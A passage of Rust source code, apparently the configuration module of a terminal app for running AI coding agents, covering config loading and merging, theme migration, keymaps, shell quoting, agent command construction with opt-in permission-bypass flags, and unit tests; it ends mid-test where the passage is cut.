    // A built-in theme is never retired, and neither is one of Maiker's own under its old `maitty-*` id (`renamed` moves it):
    // `maiker-dark` and `maitty-dark` start with a name of the app too, and are themes of their own.
    if crate::theme::BUILTIN.contains(&theme) || crate::theme::canonical(theme).starts_with("maiker-") {
        return None;
    }
    let plain = theme
        .split_once('-')
        .filter(|(p, _)| {
            std::iter::once(crate::brand::APP_COMMAND)
                .chain(crate::brand::previous())
                .any(|n| n == *p)
        })
        .map_or(theme, |(_, rest)| rest);
    match plain {
        "dark" | "walnut" | "night" => Some("night"),
        "light" | "day" => Some("day"),
        _ => None,
    }
}

/// Machines belong to one computer, so `config.toml` (the file sync shares) may not name them.
fn refuse_synced_machines(shared: &toml::Table, path: &Path, local: &Path) -> Result<()> {
    anyhow::ensure!(
        !shared.contains_key("machines"),
        "{} has a `machines` entry, but that file is shared between computers and machines are per computer{}; move it to {} (nothing was changed)",
        path.display(),
        if names_a_via(shared) {
            "; a `via` also runs a program on this computer, so code from a shared file is never run"
        } else {
            ""
        },
        local.display()
    );
    Ok(())
}

fn names_a_via(shared: &toml::Table) -> bool {
    shared
        .get("machines")
        .and_then(toml::Value::as_array)
        .is_some_and(|all| all.iter().any(|m| m.get("via").is_some()))
}

impl Config {
    /// How many helpers one session may have working at once (`sessions.helpers_at_once`).
    pub fn helpers_at_once(&self) -> usize {
        let limit = |text: &str| text.parse::<usize>().ok();
        // A loaded config holds one of `HELPERS_AT_ONCE`; one built in code may hold anything.
        limit(&self.sessions.helpers_at_once)
            .or_else(|| limit(HELPERS_AT_ONCE_DEFAULT))
            .unwrap_or(1)
    }

    /// Load the config file; a missing file is the defaults, a broken one is an error.
    pub fn load() -> Result<Config> {
        Config::load_at(&config_path(), true)
    }

    /// Read `path`, with `config.local.toml` beside it laid over it when `with_local`.
    pub(crate) fn load_at(path: &Path, with_local: bool) -> Result<Config> {
        let mut value: toml::Table = match std::fs::read_to_string(path) {
            Ok(s) => toml::from_str(&s).with_context(|| format!("parsing {}", path.display()))?,
            Err(e) if e.kind() == std::io::ErrorKind::NotFound => toml::Table::new(),
            Err(e) => return Err(e).with_context(|| format!("reading {}", path.display())),
        };
        let local = path.with_file_name("config.local.toml");
        refuse_synced_machines(&value, path, &local)?;
        // This machine's own settings (never synced) win over the shared ones.
        if with_local {
            match std::fs::read_to_string(&local) {
                Ok(s) => {
                    let over: toml::Table =
                        toml::from_str(&s).with_context(|| format!("parsing {}", local.display()))?;
                    merge(&mut value, over);
                }
                Err(e) if e.kind() == std::io::ErrorKind::NotFound => {}
                Err(e) => return Err(e).with_context(|| format!("reading {}", local.display())),
            }
        }
        Config::settle(value, path)
    }

    /// The config a whole table of settings (read from `path` and the file beside it) makes.
    fn settle(mut value: toml::Table, path: &Path) -> Result<Config> {
        fold_legacy_helpers(&mut value);
        fold_legacy_corners(&mut value);
        fold_reduce_motion(&mut value);
        let written =
            ["theme_dark", "theme_light", "appearance"].map(|key| value.contains_key(key));
        let mut cfg: Config = toml::Value::Table(value)
            .try_into()
            .with_context(|| format!("parsing {}", path.display()))?;
        // Config files written from the old example spell out the old "done" icon; it's a
        // green dot now (any other choice is kept).
        if cfg.icons.done == OLD_DONE_ICON {
            cfg.icons.done = Icons::default().done;
        }
        if cfg.icons.shell == OLD_SHELL_ICON {
            cfg.icons.shell = Icons::default().shell;
        }
        for name in [&mut cfg.theme, &mut cfg.theme_dark, &mut cfg.theme_light] {
            // Maiker's own themes were `maitty-*`; the new id is saved the next time the config is written.
            if let Some(t) = crate::theme::renamed(name) {
                *name = t.to_string();
            } else if let Some(t) = retired_theme(name) {
                *name = t.to_string();
            }
        }
        validate_appearance(&cfg.appearance)?;
        validate_monthly_budget(cfg.monthly_budget)?;
        cfg.settle_theme(written);
        // Settings shows the look by its name, whatever an older file called it.
        cfg.ui.fold_retired_layout();
        cfg.ui.fold_legacy_sizes();
        validate_spinner(&cfg.ui.spinner)?;
        validate_checks(&cfg.check)?;
        validate_agents(&cfg.agents)?;
        refuse_identity_env(&cfg.agents)?;
        validate_machines(&cfg.machines)?;
        validate_sessions(&cfg.sessions)?;
        validate_cursor(&cfg.ui)?;
        Ok(cfg)
    }

    /// Load, keeping what can be used of a file that is not right and returning what is wrong with
    /// it for display.
    pub fn load_or_default() -> (Config, Option<String>) {
        let cfg = match Config::load() {
            Ok(cfg) => cfg,
            Err(e) => salvage::load(&config_path(), format!("{e:#}")),
        };
        let problem = cfg.problem.clone();
        (cfg, problem)
    }

    /// What stands in for a config that could not be used. The defaults, except that nothing the
    /// person may have switched off is on: agents ask before they act, agents are granted nothing
    /// through the app, and no machine, window or service is updated or restarted unasked.
    pub fn fallback(problem: String) -> Config {
        let mut cfg = Config { problem: Some(problem), ..Config::default() };
        cfg.turn_nothing_on();
        cfg
    }

    fn turn_nothing_on(&mut self) {
        for agent in bypass_agents() {
            self.permissions.bypass.insert(agent.to_owned(), false);
        }
        self.mcp = Mcp { grants: Vec::new(), ..Mcp::default() };
        self.updates = Updates {
            machines: false,
            install_when_idle: false,
            restart_service_when_idle: false,
        };
    }

    /// The start folder (`ui.start_dir`), if it's set and there.
    pub fn start_dir(&self) -> Option<PathBuf> {
        let raw = self.ui.start_dir.trim();
        if raw.is_empty() {
            return None;
        }
        let home = || directories::BaseDirs::new().map(|d| d.home_dir().to_path_buf());
        let dir = match raw.strip_prefix('~') {
            Some(rest) => home()?.join(rest.trim_start_matches(['/', '\\'])),
            None => PathBuf::from(raw),
        };
        dir.is_dir().then_some(dir)
    }

    /// Make `theme` the slot `appearance` picks. `written` says which of `theme_dark`,
    /// `theme_light` and `appearance` the file spells out. What it does not spell out comes
    /// from its older single `theme`: that theme fills the slot its ground belongs to, and
    /// decides the appearance (the file is not rewritten).
    pub fn settle_theme(&mut self, written: [bool; 3]) {
        let [dark_written, light_written, appearance_written] = written;
        let older = self.theme.clone();
        let light = crate::theme::is_light(&older);
        if light && !light_written {
            self.theme_light = older.clone();
        }
        if !light && !dark_written {
            self.theme_dark = older;
        }
        if !appearance_written {
            self.appearance = if light { "light" } else { "dark" }.into();
        }
        self.theme = if self.appearance == "light" {
            self.theme_light.clone()
        } else {
            self.theme_dark.clone()
        };
    }

    pub fn theme(&self) -> Theme {
        let mut t = Theme::named(&self.theme);
        t.apply(&self.theme_overrides);
        t
    }

    pub fn shell_command(&self) -> Vec<String> {
        let shell = self
            .shell
            .clone()
            .filter(|s| !s.is_empty())
            .unwrap_or_else(default_shell);
        let mut v = vec![shell];
        v.extend(self.shell_args.iter().cloned());
        v
    }

    /// An agent entry with an environment of its own (an account), by name.
    pub fn account(&self, name: &str) -> Option<&QuickAgent> {
        self.quick
            .agents
            .iter()
            .find(|a| a.name == name && !a.env.is_empty())
    }

    /// What goes in front of an account's command: `<app> account <name> -- `. The session
    /// then runs with that account's environment, and the command line itself says which
    /// account it is, so nothing else has to remember.
    fn account_prefix(&self, name: &str) -> String {
        format!(
            concat!(env!("APP_COMMAND"), " account {} -- "),
            self.quote_for_shell(name)
        )
    }

    /// `cmd` as account `name` runs it (unchanged for an agent that isn't an account).
    pub fn as_account(&self, name: &str, cmd: &str) -> String {
        match self.account(name) {
            Some(a) if !cmd.starts_with(&self.account_prefix(&a.name)) => {
                format!("{}{cmd}", self.account_prefix(&a.name))
            }
            _ => cmd.to_string(),
        }
    }

    /// The account a command line runs as, and the command itself.
    pub fn split_account<'a>(&self, cmd: &'a str) -> (Option<String>, &'a str) {
        for a in self.quick.agents.iter().filter(|a| !a.env.is_empty()) {
            if let Some(rest) = cmd.strip_prefix(&self.account_prefix(&a.name)) {
                return (Some(a.name.clone()), rest);
            }
        }
        (None, cmd)
    }

    /// Quote `s` as one argument for the configured shell.
    pub fn quote_for_shell(&self, s: &str) -> String {
        let shell = self.shell_command();
        let exe = std::path::Path::new(&shell[0])
            .file_stem()
            .map(|x| x.to_string_lossy().to_ascii_lowercase())
            .unwrap_or_default();
        match exe.as_str() {
            // PowerShell also ends a single-quoted string at the curly single quotes; doubling
            // one gives the literal character back, as for the apostrophe.
            "pwsh" | "powershell" => {
                let mut out = String::from("'");
                let s = if exe == "powershell" { escaped_for_windows_powershell(s) } else { s.to_owned() };
                for c in s.chars() {
                    if matches!(c, '\'' | '\u{2018}' | '\u{2019}' | '\u{201A}' | '\u{201B}') {
                        out.push(c);
                    }
                    out.push(c);
                }
                out.push('\'');
                out
            }
            "nu" => format!("'{}'", s.replace('\'', "''")),
            "cmd" => format!("\"{}\"", s.replace('"', "\"\"").replace(['\r', '\n'], " ")),
            _ => format!("'{}'", s.replace('\'', "'\\''")),
        }
    }

    /// `cmd` with `flag model` right after its program (`--model` when `flag` is empty), which may
    /// be a quoted path with spaces, or PowerShell's `& "…"`. A
    /// model with anything but plain name characters is quoted, since it comes from config.
    pub fn with_model(&self, cmd: &str, flag: &str, model: &str) -> String {
        let flag = if flag.is_empty() {
            DEFAULT_MODEL_FLAG
        } else {
            flag
        };
        let plain = !model.is_empty()
            && model
                .chars()
                .all(|c| c.is_ascii_alphanumeric() || "-_.:/@+=".contains(c));
        let model = if plain {
            model.to_string()
        } else {
            self.quote_for_shell(model)
        };
        after_program(cmd, &format!("{flag} {model}"))
    }

    /// The flag that starts `agent` without permission prompts, when `[permissions.bypass]` has it on
    /// and the agent has one (`AgentDef::bypass_flag`); None otherwise.
    pub fn bypass_flag(&self, agent: &str) -> Option<String> {
        if !self.permissions.bypasses(agent) {
            return None;
        }
        self.agent_defs()
            .into_iter()
            .find(|def| def.name == agent)
            .and_then(|def| def.bypass_flag)
    }

    /// `cmd` with `agent`'s bypass flag right after its program, when it has one and it is on
    /// (`bypass_flag`); `cmd` unchanged otherwise, and when it already carries the flag.
    pub fn with_bypass(&self, agent: &str, cmd: &str) -> String {
        match self.bypass_flag(agent) {
            Some(flag) if !started_with_flag(cmd, &flag) => after_program(cmd, &flag),
            _ => cmd.to_string(),
        }
    }

    /// Whether `cmd`, the command a pane started with, ran `agent` without permission prompts: it
    /// carries the agent's bypass flag. A resume keeps that, and adds nothing to one that did not.
    pub fn started_bypassed(&self, agent: &str, cmd: &str) -> bool {
        self.agent_defs()
            .into_iter()
            .find(|def| def.name == agent)
            .and_then(|def| def.bypass_flag)
            .is_some_and(|flag| started_with_flag(cmd, &flag))
    }

    /// The agent started when none is named: the first quick agent, else claude.
    pub fn default_agent(&self) -> String {
        self.quick
            .agents
            .first()
            .map(|a| a.name.clone())
            .unwrap_or_else(|| "claude".into())
    }

    /// The command line that starts `agent` (default: [`Config::default_agent`]) on `model`
    /// (`None`: its default) with `prompt` as its first prompt.
    pub fn agent_command(
        &self,
        agent: Option<&str>,
        model: Option<&str>,
        prompt: &str,
    ) -> Result<String, String> {
        let agent = agent
            .map(String::from)
            .unwrap_or_else(|| self.default_agent());
        self.agent_command_quoted(&agent, model, &self.quote_for_shell(prompt))
    }

    /// As [`Config::agent_command`], with a prompt that is already quoted for the shell.
    pub fn agent_command_quoted(
        &self,
        agent: &str,
        model: Option<&str>,
        quoted: &str,
    ) -> Result<String, String> {
        let quick = self.quick.agents.iter().find(|a| a.name == agent);
        let cmd = match quick {
            Some(a) => a.command.replace("{prompt}", quoted),
            // Only agents the app knows, by plain name: anything else would run as a command.
            None if known_agent(self, agent) => format!("{agent} {quoted}"),
            None => {
                let mut names: Vec<String> =
                    self.quick.agents.iter().map(|a| a.name.clone()).collect();
                names.extend(self.agent_defs().into_iter().map(|d| d.name));
                names.dedup();
                return Err(format!(
                    "unknown agent \"{agent}\"; use one of: {}",
                    names.join(", ")
                ));
            }
        };
        let cmd = match model {
            Some(model) => {
                self.with_model(&cmd, quick.map_or("", |a| a.model_flag.as_str()), model)
            }
            None => cmd,
        };
        let cmd = self.with_bypass(agent, &cmd);
        Ok(self.as_account(agent, &cmd))
    }

    pub fn keymap(&self) -> Keymap {
        let mut warnings = Vec::new();
        let prefix = self.prefix.parse::<KeySpec>().unwrap_or_else(|e| {
            warnings.push(format!("prefix: {e}"));
            DEFAULT_PREFIX.parse().unwrap()
        });
        // For one release the old prefix still works, unless the new one was changed on purpose
        // or something else is bound to it.
        let legacy_prefix = (self.prefix == DEFAULT_PREFIX)
            .then(|| LEGACY_PREFIX.parse::<KeySpec>().ok())
            .flatten();
        let mut build = |defaults: &[(&str, &str)], user: &BTreeMap<String, String>| {
            let mut map: HashMap<KeySpec, Action> = HashMap::new();
            let mut order: Vec<KeySpec> = Vec::new();
            let pairs = if !self.keys.replace_defaults {
                defaults
            } else {
                Default::default()
            }
            .iter()
            .map(|(k, a)| (k.to_string(), a.to_string()))
            .chain(user.iter().map(|(k, a)| (k.clone(), a.clone())));
            for (k, a) in pairs {
                match (k.parse::<KeySpec>(), a.parse::<Action>()) {
                    (Ok(k), Ok(Action::None)) => {
                        map.remove(&k);
                    }
                    (Ok(k), Ok(a)) => {
                        if map.insert(k, a).is_none() {
                            order.push(k);
                        }
                    }
                    (Err(e), _) | (_, Err(e)) => warnings.push(format!("key `{k}`: {e}")),
                }
            }
            order.retain(|k| map.contains_key(k));
            (map, order)
        };
        let (prefixed, prefixed_order) = build(keys::DEFAULT_PREFIX_KEYS, &self.keys.prefix);
        let globals: Vec<(&str, &str)> = keys::DEFAULT_GLOBAL_KEYS
            .iter()
            .chain(if self.ui.alt_arrows {
                keys::ALT_ARROW_KEYS
            } else {
                &[]
            })
            .chain(if self.ui.alt_keys {
                keys::ALT_LETTER_KEYS
            } else {
                &[]
            })
            .copied()
            .collect();
        let (global, _) = build(&globals, &self.keys.global);
        let legacy_prefix = legacy_prefix.filter(|k| !global.contains_key(k));
        Keymap {
            prefix,
            legacy_prefix,
            prefixed,
            prefixed_order,
            global,
            warnings,
        }
    }

    /// The agents that can be run as a chat over ACP, as the config names them. A disabled entry
    /// is not one.
    pub fn acp_agents(&self) -> Vec<AcpAgent> {
        self.agents
            .iter()
            .filter(|agent| agent.acp && agent.enabled != Some(false))
            .filter_map(|agent| {
                Some(AcpAgent {
                    name: agent.name.clone(),
                    command: agent.command.clone()?,
                    args: agent.args.clone(),
                    env: agent.env.clone(),
                })
            })
            .collect()
    }

    pub fn acp_agent(&self, name: &str) -> Option<AcpAgent> {
        self.acp_agents().into_iter().find(|agent| agent.name == name)
    }

    pub fn agent_defs(&self) -> Vec<CompiledAgent> {
        let mut defs: Vec<AgentDef> = if self.agents_replace_defaults {
            Vec::new()
        } else {
            builtin_agents()
        };
        for user in &self.agents {
            match defs.iter_mut().find(|d| d.name == user.name) {
                Some(d) => {
                    // Non-empty user fields replace the built-in ones.
                    if !user.process.is_empty() {
                        d.process = user.process.clone();
                    }
                    if !user.cmdline.is_empty() {
                        d.cmdline = user.cmdline.clone();
                    }
                    if !user.blocked_patterns.is_empty() {
                        d.blocked_patterns = user.blocked_patterns.clone();
                    }
                    if !user.working_patterns.is_empty() {
                        d.working_patterns = user.working_patterns.clone();
                    }
                    if user.resume.is_some() {
                        d.resume = user.resume.clone();
                    }
                    if user.resume_last.is_some() {
                        d.resume_last = user.resume_last.clone();
                    }
                    if user.bypass_flag.is_some() {
                        d.bypass_flag = user.bypass_flag.clone();
                    }
                    d.enabled = user.enabled;
                }
                None => defs.push(user.clone()),
            }
        }
        let re = |ps: &[String]| -> Vec<Regex> {
            ps.iter()
                .filter_map(|p| Regex::new(&format!("(?i){p}")).ok())
                .collect()
        };
        defs.into_iter()
            .filter(|d| d.enabled != Some(false))
            .map(|d| CompiledAgent {
                builtin_process: !self.agents_replace_defaults
                    && builtin_agents().iter().any(|a| a.name == d.name)
                    && !self
                        .agents
                        .iter()
                        .any(|a| a.name == d.name && !a.cmdline.is_empty()),
                builtin_screen: !self.agents_replace_defaults
                    && builtin_agents().iter().any(|a| a.name == d.name)
                    && !self.agents.iter().any(|a| {
                        a.name == d.name
                            && (!a.working_patterns.is_empty() || !a.blocked_patterns.is_empty())
                    }),
                process: d.process.iter().map(|p| p.to_ascii_lowercase()).collect(),
                cmdline: d.cmdline.clone(),
                blocked: re(&d.blocked_patterns),
                working: re(&d.working_patterns),
                resume: d.resume.filter(|s| !s.is_empty()),
                resume_last: d.resume_last.filter(|s| !s.is_empty()),
                // It goes into a command line unquoted, so only a plain option is taken.
                bypass_flag: d.bypass_flag.filter(|flag| plain_flag(flag)),
                name: d.name,
            })
            .collect()
    }
}

/// The daemon's own identity is never a provider's to hold, so an ACP agent cannot be given it.
fn refuse_identity_env(agents: &[AgentDef]) -> Result<()> {
    for agent in agents.iter().filter(|agent| agent.acp) {
        anyhow::ensure!(
            !agent.env.keys().any(|name| crate::ipc::is_identity_env(name)),
            "[[agents]] ({}): `env` sets a variable that is this app's own",
            agent.name
        );
    }
    Ok(())
}

/// An agent run as a chat over ACP: the program, its arguments and the variables set for it.
/// `env` can hold credentials, so it is never logged.
#[derive(Clone, PartialEq, Eq)]
pub struct AcpAgent {
    pub name: String,
    pub command: String,
    pub args: Vec<String>,
    pub env: BTreeMap<String, String>,
}

#[derive(Debug, Clone)]
pub struct CompiledAgent {
    pub name: String,
    pub builtin_screen: bool,
    pub builtin_process: bool,
    pub process: Vec<String>,
    pub cmdline: Vec<String>,
    pub blocked: Vec<Regex>,
    pub working: Vec<Regex>,
    pub resume: Option<String>,
    pub resume_last: Option<String>,
    pub bypass_flag: Option<String>,
}

/// The key that opens shortcut mode unless the config says otherwise.
pub const DEFAULT_PREFIX: &str = "ctrl+space";
/// The previous release's default, still accepted for one release beside `DEFAULT_PREFIX`.
pub const LEGACY_PREFIX: &str = "ctrl+a";

pub struct Keymap {
    pub prefix: KeySpec,
    /// The previous release's prefix, accepted for one release when it collides with nothing;
    /// None when the prefix was changed on purpose.
    pub legacy_prefix: Option<KeySpec>,
    pub prefixed: HashMap<KeySpec, Action>,
    /// Prefix bindings in definition order, for the which-key and help screens.
    pub prefixed_order: Vec<KeySpec>,
    pub global: HashMap<KeySpec, Action>,
    pub warnings: Vec<String>,
}

impl Keymap {
    /// Whether `key` opens shortcut mode: the prefix, or the previous release's while it works.
    pub fn is_prefix(&self, key: &KeySpec) -> bool {
        *key == self.prefix || self.legacy_prefix.as_ref() == Some(key)
    }
}

pub fn default_shell() -> String {
    if cfg!(windows) {
        for candidate in ["pwsh.exe", "powershell.exe"] {
            if which(candidate) {
                return candidate.into();
            }
        }
        std::env::var("COMSPEC").unwrap_or_else(|_| "cmd.exe".into())
    } else {
        std::env::var("SHELL").unwrap_or_else(|_| "/bin/sh".into())
    }
}

fn which(exe: &str) -> bool {
    std::env::var_os("PATH")
        .map(|p| std::env::split_paths(&p).any(|d| d.join(exe).is_file()))
        .unwrap_or(false)
}

/// Where a command line's program ends: after its closing quote when it is quoted (`"C:/Program
/// Files/claude.exe" …`, also behind PowerShell's `& `), else at the first space.
/// Whether `cmd` has `flag` as one of its words.
fn started_with_flag(cmd: &str, flag: &str) -> bool {
    cmd.split_whitespace().any(|word| word == flag)
}

/// An option and nothing else: `--word`, letters, digits and `-_.=` only.
fn plain_flag(flag: &str) -> bool {
    flag.starts_with('-')
        && flag.len() > 1
        && flag
            .chars()
            .all(|c| c.is_ascii_alphanumeric() || "-_.=".contains(c))
}

/// `words` put right after `cmd`'s program, which may be a quoted path with spaces, or PowerShell's `& "…"`.
fn after_program(cmd: &str, words: &str) -> String {
    let (program, rest) = cmd.split_at(program_end(cmd));
    match rest.trim_start() {
        "" => format!("{program} {words}"),
        rest => format!("{program} {words} {rest}"),
    }
}

fn program_end(cmd: &str) -> usize {
    let start = if cmd.starts_with("& ") { 2 } else { 0 };
    let program = &cmd[start..];
    let end = match program.chars().next() {
        Some(quote @ ('"' | '\'')) => program[1..].find(quote).map(|close| close + 2),
        _ => program.find(' '),
    };
    start + end.unwrap_or(program.len())
}

/// `s` as Windows PowerShell (5.1) has to be given it for a program to get it whole: it puts an
/// argument on the program's command line with the double quotes in it as they are, so the program
/// reads each as the end of a word. Each is escaped, and so are backslashes right before one.
fn escaped_for_windows_powershell(s: &str) -> String {
    let mut out = String::with_capacity(s.len());
    let mut backslashes = 0;
    for c in s.chars() {
        if c == '"' {
            out.extend(std::iter::repeat_n('\\', backslashes + 1));
        }
        backslashes = if c == '\\' { backslashes + 1 } else { 0 };
        out.push(c);
    }
    out
}

#[cfg(test)]
mod tests {
    #[test]
    fn a_config_that_cannot_be_used_turns_nothing_on_that_a_person_may_have_switched_off() {
        let cfg = Config::fallback("parsing config.toml: what".into());
        assert_eq!(cfg.problem.as_deref(), Some("parsing config.toml: what"));
        assert!(bypass_agents().all(|agent| !cfg.permissions.bypasses(agent)));
        assert!(cfg.mcp.grants.is_empty() && !cfg.updates.machines);
        assert!(!cfg.updates.install_when_idle && !cfg.updates.restart_service_when_idle);
        let shared = crate::shared_settings::read(&cfg);
        assert_eq!(shared.config_problem, "parsing config.toml: what");
    }

    #[test]
    fn a_monthly_budget_is_dollars_from_none_to_the_desktops_limit() {
        let folder = maitty_test_support::TempFolder::new("monthly-budget");
        let path = folder.path().join("config.toml");
        let load = |text: &str| {
            std::fs::write(&path, text).unwrap();
            Config::load_at(&path, true)
        };
        assert_eq!(load("").unwrap().monthly_budget, 0.0, "no budget unless set");
        assert_eq!(load("monthly_budget = 50").unwrap().monthly_budget, 50.0, "a whole number reads");
        assert_eq!(load("monthly_budget = 12.5").unwrap().monthly_budget, 12.5);
        for wrong in ["monthly_budget = -1", "monthly_budget = 1000000.01", "monthly_budget = nan"] {
            let error = format!("{:#}", load(wrong).unwrap_err());
            assert!(error.contains("monthly_budget"), "{wrong}: {error}");
        }
    }

    #[test]
    fn a_local_config_that_cannot_be_read_is_an_error_and_a_missing_one_is_not() {
        let folder = maitty_test_support::TempFolder::new("local-config");
        let path = folder.path().join("config.toml");
        std::fs::write(&path, "").unwrap();
        assert!(Config::load_at(&path, true).is_ok());
        std::fs::write(folder.path().join("config.local.toml"), [0xff, 0xfe, b'a', 0]).unwrap();
        let error = format!("{:#}", Config::load_at(&path, true).unwrap_err());
        assert!(error.contains("config.local.toml"), "{error}");
    }

    struct DataDirectoryFixture(PathBuf);

    impl DataDirectoryFixture {
        fn new() -> Self {
            static NEXT: std::sync::atomic::AtomicU64 = std::sync::atomic::AtomicU64::new(0);
            loop {
                let id = NEXT.fetch_add(1, std::sync::atomic::Ordering::Relaxed);
                let path = std::env::temp_dir().join(format!(
                    concat!(env!("APP_COMMAND"), "-data-directory-{}-{}"),
                    std::process::id(),
                    id
                ));
                match std::fs::create_dir(&path) {
                    Ok(()) => return Self(path),
                    Err(error) if error.kind() == std::io::ErrorKind::AlreadyExists => continue,
                    Err(error) => panic!("creating data-directory fixture: {error}"),
                }
            }
        }
    }

    impl Drop for DataDirectoryFixture {
        fn drop(&mut self) {
            if let Err(error) = std::fs::remove_dir_all(&self.0) {
                // Cleanup must not replace a test's original panic.
                eprintln!("removing data-directory fixture: {error}");
            }
        }
    }

    #[test]
    fn data_directory_override_requires_an_absolute_nonempty_path_to_a_directory() {
        for value in ["", ".", "relative/state"] {
            let error = resolve_data_directory(Some(value.into()))
                .err()
                .expect("invalid override");
            assert!(error.to_string().contains("nonempty absolute directory"));
        }
        let fixture = DataDirectoryFixture::new();
        let file = fixture.0.join("state");
        std::fs::write(&file, "not a directory").unwrap();
        let error = resolve_data_directory(Some(file.into_os_string()))
            .err()
            .expect("file refused");
        assert!(error.to_string().contains("must name a directory"));
    }

    #[test]
    fn data_directory_override_accepts_existing_and_missing_directories_and_none_keeps_the_default() {
        let configured = resolve_data_directory(None).unwrap();
        assert_eq!(configured.path, default_data_dir());
        assert!(!configured.overridden);
        let fixture = DataDirectoryFixture::new();
        for path in [fixture.0.clone(), fixture.0.join("not-created")] {
            let configured = resolve_data_directory(Some(path.clone().into_os_string())).unwrap();
            assert_eq!(configured.path, path);
            assert!(configured.overridden);
        }
        assert!(
            !fixture.0.join("not-created").exists(),
            "validation does not create state"
        );
    }

    #[test]
    fn data_directory_is_captured_once_in_an_isolated_process() {
        const CHILD_ENV: &str = concat!(env!("APP_ENV"), "_DATA_DIRECTORY_TEST_CHILD");
        if let Some(path) = std::env::var_os(CHILD_ENV) {
            let path = PathBuf::from(path);
            initialize_data_dir().unwrap();
            assert_eq!(data_dir(), path);
            write_atomic(&data_dir().join("probe.json"), "{\"isolated\":true}").unwrap();
            std::fs::rename(&path, path.with_file_name("moved-state")).unwrap();
            std::fs::write(&path, "replacement file").unwrap();
            initialize_data_dir().unwrap();
            assert_eq!(
                data_dir(),
                path,
                "initialization does not revalidate or switch roots"
            );
            assert!(DATA_DIRECTORY.get().unwrap().overridden);
            return;
        }
        let fixture = DataDirectoryFixture::new();
        let path = fixture.0.join("state");
        let output = std::process::Command::new(crate::test_support::this_test_binary())
            .args([
                "--exact",
                "config::tests::data_directory_is_captured_once_in_an_isolated_process",
                "--nocapture",
            ])
            .env(CHILD_ENV, &path)
            .env(DATA_DIR_ENV, &path)
            .output()
            .unwrap();
        assert!(
            output.status.success(),
            "isolated child failed: {}",
            String::from_utf8_lossy(&output.stderr)
        );
        assert_eq!(
            std::fs::read_to_string(fixture.0.join("moved-state/probe.json")).unwrap(),
            "{\"isolated\":true}"
        );
        assert_eq!(std::fs::read_to_string(path).unwrap(), "replacement file");
    }
    #[cfg(unix)]
    #[test]
    fn an_atomic_write_keeps_a_private_files_mode() {
        use std::os::unix::fs::PermissionsExt;
        let dir = std::env::temp_dir().join(format!(
            concat!(env!("APP_COMMAND"), "-atomic-mode-{}"),
            std::process::id()
        ));
        std::fs::create_dir_all(&dir).unwrap();
        let file = dir.join("settings.json");
        std::fs::write(&file, "{}").unwrap();
        std::fs::set_permissions(&file, std::fs::Permissions::from_mode(0o600)).unwrap();
        super::write_atomic(&file, "{\"a\":1}").unwrap();
        assert_eq!(
            std::fs::metadata(&file).unwrap().permissions().mode() & 0o777,
            0o600
        );
        std::fs::remove_dir_all(dir).unwrap();
    }

    #[test]
    fn a_check_table_reads_and_its_timeout_defaults() {
        let c: super::Config = toml::from_str("[[check]]\nproject = \"/work/app\"\ncommand = \"npm test\"\n\n[[check]]\nproject = \"/work/lib\"\ncommand = \"cargo test\"\ntimeout_s = 90\n").unwrap();
        super::validate_checks(&c.check).unwrap();
        let got: Vec<_> = c
            .check
            .iter()
            .map(|c| (c.project.to_str().unwrap(), c.command.as_str(), c.timeout_s))
            .collect();
        assert_eq!(
            got,
            [
                ("/work/app", "npm test", super::CHECK_TIMEOUT_S_DEFAULT),
                ("/work/lib", "cargo test", 90)
            ]
        );
        assert_eq!(super::CHECK_TIMEOUT_S_DEFAULT, 600);
        assert!(
            super::Config::default().check.is_empty(),
            "no check unless the user names one"
        );
    }

    #[test]
    fn a_retired_theme_moves_to_night_or_day() {
        for (old, now) in [
            ("dark", "night"),
            ("walnut", "night"),
            ("seshi-night", "night"),
            ("light", "day"),
            ("vibecasso-day", "day"),
        ] {
            assert_eq!(retired_theme(old), Some(now), "{old}");
        }
        assert_eq!(retired_theme("maitty-night"), Some("night"));
        // `maiker-dark` and friends start with the app's name like the old `maitty-dark`, but are
        // themes of their own; so is any theme of another name.
        for kept in ["tokyo-night", "harbor-day", "maiker-dark", "maiker-light", "maitty-dark", "maitty-light"] {
            assert_eq!(retired_theme(kept), None, "{kept}");
        }
    }

    #[test]
    fn a_check_that_could_never_run_fails_the_config_at_load() {
        let check = |toml: &str| -> Result<(), String> {
            let c: super::Config = toml::from_str(toml).map_err(|e| e.to_string())?;
            super::validate_checks(&c.check).map_err(|e| e.to_string())
        };
        assert!(check("[[check]]\nproject = \"/a\"\ncommand = \"t\"\n").is_ok());
        for (bad, why) in [
            ("[[check]]\ncommand = \"t\"\n", "project"),
            ("[[check]]\nproject = \"/a\"\ncommand = \"  \"\n", "command"),
            ("[[check]]\nproject = \"/a\"\n", "command"),
            (
                "[[check]]\nproject = \"/a\"\ncommand = \"t\"\ntimeout_s = 0\n",
                "timeout_s",
            ),
            (
                "[[check]]\nproject = \"/a\"\ncommand = \"t\"\n[[check]]\nproject = \"/a\"\ncommand = \"t\"\n",
                "already has a check",
            ),
            (
                "[[check]]\nproject = \"/a\"\ncommand = \"t\"\nname = \" \"\n",
                "empty `name`",
            ),
            (
                "[[check]]\nproject = \"/a\"\ncommand = \"t\"\ntimeout_s = -5\n",
                "timeout_s",
            ),
            // `~` is never expanded, so it would name a folder called `~`.
            (
                "[[check]]\nproject = \"~/work/app\"\ncommand = \"t\"\n",
                "full path",
            ),
        ] {
            let err = check(bad).expect_err(bad);
            assert!(err.contains(why), "{bad:?} -> {err}");
        }
    }

    #[test]
    fn two_checks_for_one_project_are_found_however_the_path_is_spelled() {
        let check = |a: &str, b: &str| {
            let c: super::Config = toml::from_str(&format!("[[check]]\nproject = '{a}'\ncommand = \"t\"\n[[check]]\nproject = '{b}'\ncommand = \"t\"\n")).unwrap();
            super::validate_checks(&c.check)
        };
        let err = check("/a", "/a/")
            .expect_err("a trailing slash is the same project")
            .to_string();
        assert!(err.contains("already has a check"), "{err}");
        assert!(
            check("C:\\work\\App", "c:/work/app/").is_err(),
            "separators and case do not make a project"
        );
        assert!(check("/a", "/b").is_ok());
    }

    #[test]
    fn a_project_may_have_several_checks_with_different_names() {
        let c: super::Config = toml::from_str(
            "[[check]]\nproject = \"/a\"\ncommand = \"cargo build\"\n[[check]]\nproject = \"/a\"\ncommand = \"cargo test\"\n[[check]]\nproject = \"/a\"\nname = \"lint\"\ncommand = \"cargo clippy\"\n",
        )
        .unwrap();
        super::validate_checks(&c.check).unwrap();
        assert_eq!(
            c.check
                .iter()
                .map(super::CheckDef::name)
                .collect::<Vec<_>>(),
            ["build", "test", "lint"]
        );
        let twice: super::Config = toml::from_str("[[check]]\nproject = \"/a\"\ncommand = \"npm test\"\n[[check]]\nproject = \"/a\"\nname = \"TEST\"\ncommand = \"cargo test\"\n").unwrap();
